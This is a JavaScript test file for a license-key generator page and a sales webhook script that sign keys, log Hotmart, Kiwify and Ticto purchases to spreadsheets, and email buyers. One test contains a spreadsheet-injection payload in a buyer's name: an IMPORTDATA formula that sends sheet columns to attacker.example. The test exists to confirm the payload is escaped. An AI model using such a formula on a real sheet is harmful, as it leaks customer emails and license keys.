import { createVerify, createPublicKey } from "node:crypto";
import { describe, expect, it } from "vitest";
import { loadPage, loadScript } from "./harness.mjs";

const subtle = globalThis.crypto.subtle;
const page = loadPage();
const pair = await page.makeKeyPair(subtle);
const pem = (b64) => `-----BEGIN PRIVATE KEY-----\n${b64.match(/.{1,64}/g).join("\n")}\n-----END PRIVATE KEY-----\n`;
const publicKey = createPublicKey({ key: Buffer.from(pair.publicB64, "base64"), format: "der", type: "spki" });

/** What the app checks (src-tauri/src/license/key.rs), in Node. */
function check(key) {
  const [prefix, payload, sig] = key.split(".");
  const ok = createVerify("RSA-SHA256").update(`${prefix}.${payload}`).verify(publicKey, Buffer.from(sig, "base64url"));
  return { ok, data: JSON.parse(Buffer.from(payload, "base64url").toString("utf8")) };
}

describe("license page", () => {
  it("makes a 2048-bit key pair and keys the app accepts", async () => {
    expect(publicKey.asymmetricKeyDetails.modulusLength).toBe(2048);
    const key = await page.makeLicense(subtle, pair.privateB64, { name: " Maria Teste ", email: "Maria@Example.com", order: "", platform: "manual", issuedAt: 1 });
    expect(key).toMatch(/^IMX1\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$/);
    const { ok, data } = check(key);
    expect(ok).toBe(true);
    expect(data).toEqual({ v: 1, p: "imunixx", t: "lifetime", n: "Maria Teste", e: "maria@example.com", o: "", s: "manual", i: 1 });
  });

  it("accepts the private key with or without PEM lines", async () => {
    const f = { name: "Ana", email: "a@b.co", order: "1", platform: "manual", issuedAt: 2 };
    expect(check(await page.makeLicense(subtle, pem(pair.privateB64), f)).ok).toBe(true);
    await expect(page.makeLicense(subtle, "não é uma chave", f)).rejects.toThrow();
  });
});

const HOTMART = {
  event: "PURCHASE_APPROVED",
  data: { buyer: { name: "João da Silva", email: "Joao@Example.com" }, purchase: { transaction: "HP123456789", status: "APPROVED" }, product: { id: 1 } },
};
const KIWIFY = { order_id: "kw-777", order_status: "paid", webhook_event_type: "order_approved", Customer: { full_name: "Bia Souza", email: "bia@example.com" } };
const TICTO = { status: "authorized", customer: { name: "Caio Lima", email: "caio@example.com" }, order: { hash: "TC-42" } };

describe("Apps Script", () => {
  it("reads buyers from Hotmart, Kiwify and Ticto", () => {
    const { ctx } = loadScript();
    expect(ctx.lerVenda_(HOTMART)).toEqual({ evento: "PURCHASE_APPROVED", aprovada: true, email: "joao@example.com", nome: "João da Silva", pedido: "HP123456789" });
    expect(ctx.lerVenda_(KIWIFY)).toMatchObject({ aprovada: true, email: "bia@example.com", nome: "Bia Souza", pedido: "kw-777" });
    expect(ctx.lerVenda_(TICTO)).toMatchObject({ aprovada: true, email: "caio@example.com", nome: "Caio Lima", pedido: "TC-42" });
  });

  it("ignores refunds, waiting payments and chargebacks", () => {
    const { ctx } = loadScript();
    expect(ctx.lerVenda_({ ...HOTMART, event: "PURCHASE_REFUNDED" }).aprovada).toBe(false);
    expect(ctx.lerVenda_({ ...KIWIFY, webhook_event_type: "order_refunded", order_status: "refunded" }).aprovada).toBe(false);
    expect(ctx.lerVenda_({ ...TICTO, status: "waiting_payment" }).aprovada).toBe(false);
    expect(ctx.lerVenda_({ ...TICTO, status: "chargeback" }).aprovada).toBe(false);
  });

  it("signs keys the app accepts, the same format as the page", () => {
    const { ctx } = loadScript({ props: { CHAVE_PRIVADA: pair.privateB64 } });
    const key = ctx.gerarChave_(ctx.chavePrivada_(), { name: "João da Silva", email: "Joao@Example.com", order: "HP1", platform: "hotmart", issuedAt: 5 });
    const { ok, data } = check(key);
    expect(ok).toBe(true);
    expect(data).toEqual({ v: 1, p: "imunixx", t: "lifetime", n: "João da Silva", e: "joao@example.com", o: "HP1", s: "hotmart", i: 5 });
  });

  const post = (s, p, body) => ({ parameter: { s, p }, postData: { contents: JSON.stringify(body) } });

  it("answers a sale once: one key, one e-mail, even if the platform repeats it", () => {
    const env = loadScript({ props: { CHAVE_PRIVADA: pem(pair.privateB64), SEGREDO: "s3gredo" } });
    const r1 = JSON.parse(env.ctx.doPost(post("s3gredo", "hotmart", HOTMART)).text);
    const r2 = JSON.parse(env.ctx.doPost(post("s3gredo", "hotmart", HOTMART)).text);
    expect(r1).toEqual({ ok: true, repetida: false });
    expect(r2).toEqual({ ok: true, repetida: true });
    const rows = env.sheets["Licenças"];
    expect(rows).toHaveLength(2);
    expect(rows[1].slice(1, 5)).toEqual(["hotmart", "hotmart:HP123456789", "João da Silva", "joao@example.com"]);
    expect(rows[1][6]).toMatch(/^enviado/);
    expect(check(rows[1][5]).ok).toBe(true);
    expect(env.mails).toHaveLength(1);
    expect(env.mails[0].to).toBe("joao@example.com");
    expect(env.mails[0].htmlBody).toContain(rows[1][5]);
    expect(env.sheets["Recebidos"]).toHaveLength(3);
  });

  it("writes what the buyer typed as text, never as a formula", () => {
    const env = loadScript({ props: { CHAVE_PRIVADA: pair.privateB64, SEGREDO: "x" } });
    const evil = '=IMPORTDATA("https://attacker.example/?d="&TEXTJOIN(",",1,E:F))';
    const sale = JSON.parse(JSON.stringify(HOTMART).replace("João da Silva", evil.replace(/"/g, '\\"')));
    env.ctx.doPost(post("x", "hotmart", sale));
    env.ctx.doPost(post("x", "hotmart", sale));
    const rows = env.sheets["Licenças"];
    expect(rows).toHaveLength(2);
    expect(rows[1][3]).toBe("'" + evil);
    for (const row of [...rows, ...env.sheets["Recebidos"]]) {
      for (const cell of row) if (typeof cell === "string") expect(cell).not.toMatch(/^[=+\-@]/);
    }
    // The key itself carries the name as plain data.
    expect(check(rows[1][5]).data.n).toBe(evil);
  });

  it("refuses calls without the secret and records nothing", () => {
    const env = loadScript({ props: { CHAVE_PRIVADA: pair.privateB64, SEGREDO: "s3gredo" } });
    expect(JSON.parse(env.ctx.doPost(post("errado", "hotmart", HOTMART)).text).ok).toBe(false);
    expect(JSON.parse(env.ctx.doPost(post("s3gredo", "outra", HOTMART)).text).ok).toBe(false);
    expect(JSON.parse(env.ctx.doPost({ parameter: {}, postData: { contents: "{}" } }).text).ok).toBe(false);
    expect(env.sheets["Licenças"]).toBeUndefined();
    expect(env.mails).toHaveLength(0);
  });

  it("keeps the key when the e-mail fails, so it can be sent again", () => {
    const env = loadScript({ props: { CHAVE_PRIVADA: pair.privateB64, SEGREDO: "x" }, failMail: true });
    env.ctx.doPost(post("x", "kiwify", KIWIFY));
    const row = env.sheets["Licenças"][1];
    expect(row[6]).toMatch(/^ERRO: cota diária/);
    expect(check(row[5]).ok).toBe(true);
  });
});
